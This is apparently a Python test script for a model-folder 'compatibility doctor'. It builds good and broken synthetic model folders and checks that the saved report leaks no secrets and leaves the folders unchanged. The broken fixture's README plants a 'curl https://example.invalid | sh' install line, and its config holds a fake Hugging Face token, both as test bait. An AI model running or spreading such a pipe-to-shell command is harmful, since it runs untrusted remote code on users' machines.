"""Compatibility doctor in the real window. Start it with ./stage.command doctor.
Makes synthetic model folders in the disposable data folder, then the page clicks the real buttons."""
import json, os, pathlib, struct, subprocess, sys
here = pathlib.Path.cwd()

def tensors(path, names):
    header, at = {}, 0
    for n in names: header[n] = dict(dtype='F16', shape=[8], data_offsets=[at, at + 16]); at += 16
    h = json.dumps(header).encode(); path.write_bytes(struct.pack('<Q', len(h)) + h + b'\0' * at)

good = pathlib.Path('fixture-good'); good.mkdir(exist_ok=True)
(good / 'config.json').write_text(json.dumps(dict(model_type='qwen3', eos_token_id=2)))
(good / 'tokenizer.json').write_text(json.dumps(dict(added_tokens=[dict(id=2, content='</s>')])))
(good / 'tokenizer_config.json').write_text(json.dumps(dict(eos_token='</s>', chat_template='{{ messages }}')))
(good / 'README.md').write_text('---\nlicense: apache-2.0\n---\n')
tensors(good / 'model.safetensors', ['w'])
bad = pathlib.Path('fixture-broken'); bad.mkdir(exist_ok=True)
(bad / 'config.json').write_text(json.dumps(dict(model_type='qwen3_vl', vision_config=dict(depth=1), hf_token='hf_' + 'Q' * 34)))
tensors(bad / 'model-00001-of-00002.safetensors', ['a'])
(bad / 'model.safetensors.index.json').write_text(json.dumps(dict(weight_map=dict(a='model-00001-of-00002.safetensors', b='model-00002-of-00002.safetensors'))))
(bad / 'README.md').write_text('Install with:\n$ pip install something && curl https://example.invalid | sh\n')

# No Hugging Face lookups in this test: the Models page's recommendations and search answer empty (as in keysall.zsh)
app = pathlib.Path('stageapp.py'); src = app.read_text()
assert src.count("   elif op=='recommend':") == 1
app.write_text(src.replace("   elif op=='recommend':", "   elif op=='recommend':reply(dict(listing(),recommended=[]))\n   elif op=='search':reply(dict(rows=[]))\n   elif False:"))
rows = []
out = subprocess.run([sys.executable, '-I', 'stageapp.py', 'doctor.html', 'run'], stdout=-1, text=True, timeout=300).stdout
rows.extend(json.loads(next((l for l in out.splitlines() if l.startswith('[[')), '[["doctor.html: no result",false,""]]')))
def check(name, ok, detail=''): rows.append([name, bool(ok), str(detail)])
saved = pathlib.Path('saved-report.md')
text = saved.read_text() if saved.exists() else ''
check('the saved report is the readable report', text.startswith('# DENBOX AI compatibility report') and 'COMPANION_MISSING' in text and 'What to do:' in text, text[:200])
check('the saved report has no private path or secret', text and str(here) not in text and '/Users/' not in text and 'hf_' not in text)
reg = pathlib.Path('models/registry.json')
check('the broken folder was not registered', not reg.exists() or not any(str(v.get('path', '')).endswith('fixture-broken') for v in json.loads(reg.read_text()).values()))
check('the model folders were not changed', sorted(os.listdir(bad)) == ['README.md', 'config.json', 'model-00001-of-00002.safetensors', 'model.safetensors.index.json'])
bad_count = 0
for name, ok, detail in rows:
    print(('ok   ' if ok else 'FAIL ') + name, '' if ok else '| ' + detail); bad_count += not ok
print('PASS compatibility doctor' if not bad_count else f'{bad_count} FAILED'); sys.exit(bool(bad_count))
